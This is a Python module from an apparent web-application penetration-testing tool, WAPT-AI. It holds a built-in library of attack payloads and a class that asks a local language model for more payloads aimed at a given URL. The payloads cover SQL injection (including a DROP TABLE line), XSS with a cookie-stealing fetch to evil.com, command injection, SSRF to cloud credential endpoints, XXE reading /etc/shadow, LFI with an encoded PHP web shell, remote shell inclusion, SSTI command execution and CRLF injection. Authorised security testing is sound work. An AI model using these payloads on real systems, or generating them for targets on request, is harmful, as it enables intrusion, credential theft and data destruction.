"""
WAPT-AI — AI Payload Generator
Generates context-aware attack payloads using Ollama/llama3.2:3b
Falls back to a comprehensive built-in library when AI is unavailable
"""

from typing import Dict, List, Optional
from utils.logger import get_logger

logger = get_logger(__name__)

# ─── Built-in payload library ────────────────────────────────────────────────

DEFAULTS: Dict[str, List[str]] = {
    "sql_injection": [
        "' OR '1'='1", "' OR '1'='1' --", "' OR '1'='1' /*",
        "admin' --", "admin' #", "' OR 1=1--",
        "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "' AND SLEEP(5)--", "' AND BENCHMARK(5000000,MD5('x'))--",
        "1' ORDER BY 1--+", "1' ORDER BY 2--+", "1' ORDER BY 3--+",
        "' AND extractvalue(1,concat(0x7e,database()))--",
        "' AND updatexml(1,concat(0x7e,database()),1)--",
        "1; DROP TABLE users--", "' OR 'x'='x", "105 OR 1=1",
        "' OR 1=1#", "') OR ('1'='1",
    ],
    "xss": [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg/onload=alert('XSS')>",
        "<iframe src=javascript:alert('XSS')>",
        "<body onload=alert('XSS')>",
        "javascript:alert('XSS')",
        "\"><script>alert(String.fromCharCode(88,83,83))</script>",
        "<svg><script>alert&#40;'XSS'&#41;</script>",
        "<img src=\"x\" onerror=\"alert`1`\">",
        "<details open ontoggle=alert(1)>",
        "';alert('XSS')//",
        "<script>fetch('//evil.com?c='+document.cookie)</script>",
        "<input autofocus onfocus=alert(1)>",
        "{{constructor.constructor('alert(1)')()}}",
    ],
    "command_injection": [
        "; ls -la", "| ls -la", "& ls -la", "`ls -la`", "$(ls -la)",
        "; cat /etc/passwd", "| cat /etc/passwd",
        "; whoami", "| whoami",
        "; sleep 5", "| sleep 5", "&& sleep 5",
        "; ping -c 5 127.0.0.1", "| ping -c 5 127.0.0.1",
        "; id", "| id", "$(id)", "`id`",
        "; uname -a", "& uname -a",
    ],
    "ssrf": [
        "http://127.0.0.1", "http://localhost", "http://0.0.0.0",
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
        "http://[::1]", "http://2130706433", "http://0x7f000001",
        "file:///etc/passwd", "file:///c:/windows/win.ini",
        "http://192.168.1.1", "http://10.0.0.1",
        "dict://127.0.0.1:6379/info",
        "gopher://127.0.0.1:25/",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/xxe">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]>',
        '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/shadow">]><root>&test;</root>',
    ],
    "path_traversal": [
        "../../../etc/passwd", "..\\..\\..\\windows\\win.ini",
        "....//....//....//etc/passwd",
        # Note: intentional literal strings below
        "..%2F..%2F..%2Fetc%2Fpasswd",
        "..%5c..%5c..%5cwindows%5cwin.ini",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "..;/..;/..;/etc/passwd",
        "/var/www/../../etc/passwd",
        "....\/....\/....\/etc/passwd",
        "%252e%252e%252fetc%252fpasswd",
    ],
    "lfi": [
        "../../../etc/passwd", "..\\..\\..\\windows\\win.ini",
        "/etc/passwd", "/etc/shadow", "/etc/hosts",
        "C:\\windows\\win.ini", "C:\\boot.ini",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=string.rot13/resource=index.php",
        "php://input", "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",
        "expect://id", "zip://shell.jpg%23webshell.php",
    ],
    "rfi": [
        "http://evil.com/shell.txt",
        "https://evil.com/shell.php",
        "//evil.com/shell.txt",
        "http://evil.com/shell.txt%00",
    ],
    "ssti": [
        "{{7*7}}", "${7*7}", "<%= 7*7 %>", "{7*7}", "${{7*7}}", "#{7*7}",
        "{{config}}", "{{config.items()}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{%import os%}{{os.system('id')}}",
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "@(7+7)", "#{ 7 * 7 }",
    ],
    "ldap_injection": [
        "*", "*)(&", "*)(uid=*", "admin)(&(password=*",
        "*)(objectClass=*", "*))(|(cn=*", ")(cn=*))(|(cn=*",
    ],
    "xml_injection": [
        "<foo>test</foo>",
        "<?xml version='1.0'?><foo>test</foo>",
        "</foo><injected>pwned</injected><foo>",
        "<test><foo>bar</foo></test>",
    ],
    "crlf": [
        "%0d%0aSet-Cookie:waptai=1",
        "%0d%0aLocation:http://evil.com",
        "%0ASet-Cookie:waptai=1",
        "%0D%0ASet-Cookie:waptai=1",
    ],
}


class AIPayloadGenerator:
    """Generate attack payloads, optionally enhanced by Ollama."""

    def __init__(self, ai_provider, config: Dict):
        self.ai       = ai_provider
        self.config   = config
        self.use_ai   = (
            ai_provider is not None
            and config.get('vulnerability_scanner', {})
                       .get('payload_generation', {})
                       .get('use_ai', True)
        )

    # ── Public API ────────────────────────────────────────────────────────────

    def generate(self, context: Dict) -> Dict[str, List[str]]:
        """Return payload dict keyed by attack type."""
        payloads: Dict[str, List[str]] = {}
        for attack in DEFAULTS:
            payloads[attack] = self._build(attack, context)
        return payloads

    # ── Internal ──────────────────────────────────────────────────────────────

    def _build(self, attack: str, context: Dict) -> List[str]:
        base = list(DEFAULTS.get(attack, []))
        if not self.use_ai:
            return base

        ai_extra = self._ai_payloads(attack, context)
        # AI payloads go first; dedup while preserving order
        seen = set()
        merged = []
        for p in ai_extra + base:
            if p not in seen:
                seen.add(p)
                merged.append(p)
        return merged

    def _ai_payloads(self, attack: str, context: Dict) -> List[str]:
        url    = context.get('url', 'unknown')
        params = context.get('params', 'unknown')
        prompt = (
            f"Generate 8 advanced, unique {attack.replace('_', ' ')} payloads "
            f"for a web app with URL: {url} and parameters: {params}. "
            "Output ONLY the raw payloads, one per line, no numbering or explanation."
        )
        try:
            return self.ai.generate_list(prompt, limit=8)
        except Exception as e:
            logger.debug(f"AI payload generation failed for {attack}: {e}")
            return []
